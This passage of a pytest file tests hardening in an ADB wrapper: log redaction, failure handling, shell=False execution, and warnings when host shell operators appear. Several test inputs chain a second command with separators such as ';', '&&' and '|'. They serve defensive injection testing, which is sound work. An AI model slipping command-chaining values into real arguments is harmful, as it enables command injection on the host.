    fake_sp._result = _FakeCompleted(returncode=1, stdout=b"", stderr=b"error: device offline")
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        adb.sendText(SECRET_TEXT)

    assert SECRET_TEXT not in caplog.text
    assert "退出码 1" in caplog.text
    assert "device offline" in caplog.text


def test_timeout_error_log_is_redacted(adb, fake_sp, caplog):
    """超时降级写日志时也不得出现载荷与序列号。"""
    fake_sp._raise_exc = subprocess.TimeoutExpired(cmd="adb", timeout=30.0)
    with caplog.at_level(logging.ERROR, logger=adbutils.__name__):
        assert adb.sendText(SECRET_TEXT) is None

    assert SECRET_TEXT not in caplog.text
    assert "emulator-5554" not in caplog.text
    assert "命令超时" in caplog.text


@pytest.mark.parametrize(
    "exc",
    [
        ValueError("embedded null byte"),
        TypeError("expected str, bytes or os.PathLike object, not int"),
        OSError(13, "Permission denied"),
    ],
)
def test_run_swallows_every_failure_mode(monkeypatch, exc):
    """所有失败模式统一「返回空串 + 可观测痕迹」，没有任何一条能把异常漏给调用方。"""
    fake = _FakeSubprocess(raise_exc=exc)
    monkeypatch.setattr(adbutils, "subprocess", fake)
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="emulator-5554")

    assert u.deviceState() == ""
    assert u.clearAppData("com.android.settings") == ""
    assert u.touch(1, 2) is None
    assert u.last_returncode is None


# ── 15. S6：本机 shell 操作符不再可用，但要留痕 ─────────────────────────────


@pytest.mark.parametrize("operator,needle", [("|", "|"), (";", ";"), ("&&", "&"), (">", ">")])
def test_local_shell_operators_warn_but_stay_ordinary_arguments(
    adb,
    fake_sp,
    caplog,
    operator,
    needle,
):
    """管道/重定向被降级为普通字符：仍发出（兼容不抛异常），但必须有 warning 说明。"""
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        result = adb.adbCmd("getprop ro.product.model %s grep Pixel" % operator)

    assert result == ""
    assert "本机 shell 操作符" in caplog.text
    assert "Pixel" not in caplog.text
    argv, kwargs = _last(fake_sp)
    assert kwargs["shell"] is False
    assert needle in " ".join(argv)  # 字符确实作为参数抵达 adb


@pytest.mark.parametrize(
    "method,args",
    [
        ("screencapToPc", ("/sdcard/a.png",)),
        ("sendText", ("a; b",)),
        ("startWebpage", ("http://x.cn/a?b=1&c=2",)),
        ("clearAppData", ("com.android.settings",)),
        ("matchAppList", ("qq",)),
        ("touch", (1, 2)),
        ("swipe", (1, 2, 3, 4, 300)),
    ],
)
def test_device_shell_entries_never_warn_about_local_operators(adb, fake_sp, caplog, method, args):
    """M-D：设备通路的 > ; & | 都是合法的设备侧语义，任何方法都不该触发 S6 告警。"""
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        getattr(adb, method)(*args)

    assert "本机 shell 操作符" not in caplog.text
    assert fake_sp.calls, "%s 应正常发出" % method


def test_device_shell_redirect_survives_in_pass_through_entry(adb, fake_sp, caplog):
    """直通口 shell() 里的 > 也属于设备侧语义，同样不告警且原样抵达 adb。"""
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        adb.shell("screencap -p > /sdcard/b.png")

    assert "本机 shell 操作符" not in caplog.text
    assert _last(fake_sp)[0][4] == "screencap -p > /sdcard/b.png"


def test_timeout_getter_contract(adb, fake_sp):
    """M-F：timeout 的读写契约——初值 None、写回什么读什么、非法值保留旧值。"""
    assert adb.timeout is None

    adb.timeout = 42.0
    assert adb.timeout == 42.0

    adb.timeout = None
    assert adb.timeout is None

    adb.timeout = 42.0
    adb.timeout = "nope"
    assert adb.timeout == 42.0


@pytest.mark.parametrize("method", ["adbCmd", "adb"])
def test_host_entry_docstrings_declare_the_shell_semantic_change(method):
    """S6(a)：本机两个入口的 docstring 必须写明「不再经本机 shell，管道等不可用」。"""
    doc = getattr(adbutils.AdbUtils, method).__doc__ or ""
    assert "本机 shell" in doc
    assert "管道" in doc


# ── 16. S7：拆词失败不得把请求发出去 ────────────────────────────────────────


def test_unclosed_quote_in_host_args_sends_nothing(adb, fake_sp):
    """未闭合引号：原实现由 sh 报语法错误、adb 从未 exec；现在同样不得 exec。"""
    assert adb.adbCmd("install 'a.apk") == ""

    assert fake_sp.calls == [], "拆词失败时绝不能降级后继续发出请求"
    assert "未闭合引号" in adb.last_stderr
    assert adb.last_returncode is None


def test_unclosed_quote_in_nested_call_sends_nothing(adb, fake_sp):
    """经 adb() 入口也一样：拆词失败即放弃。"""
    assert adb.adb("uninstall 'com.x") == ""
    assert fake_sp.calls == []
    assert "未闭合引号" in adb.last_stderr
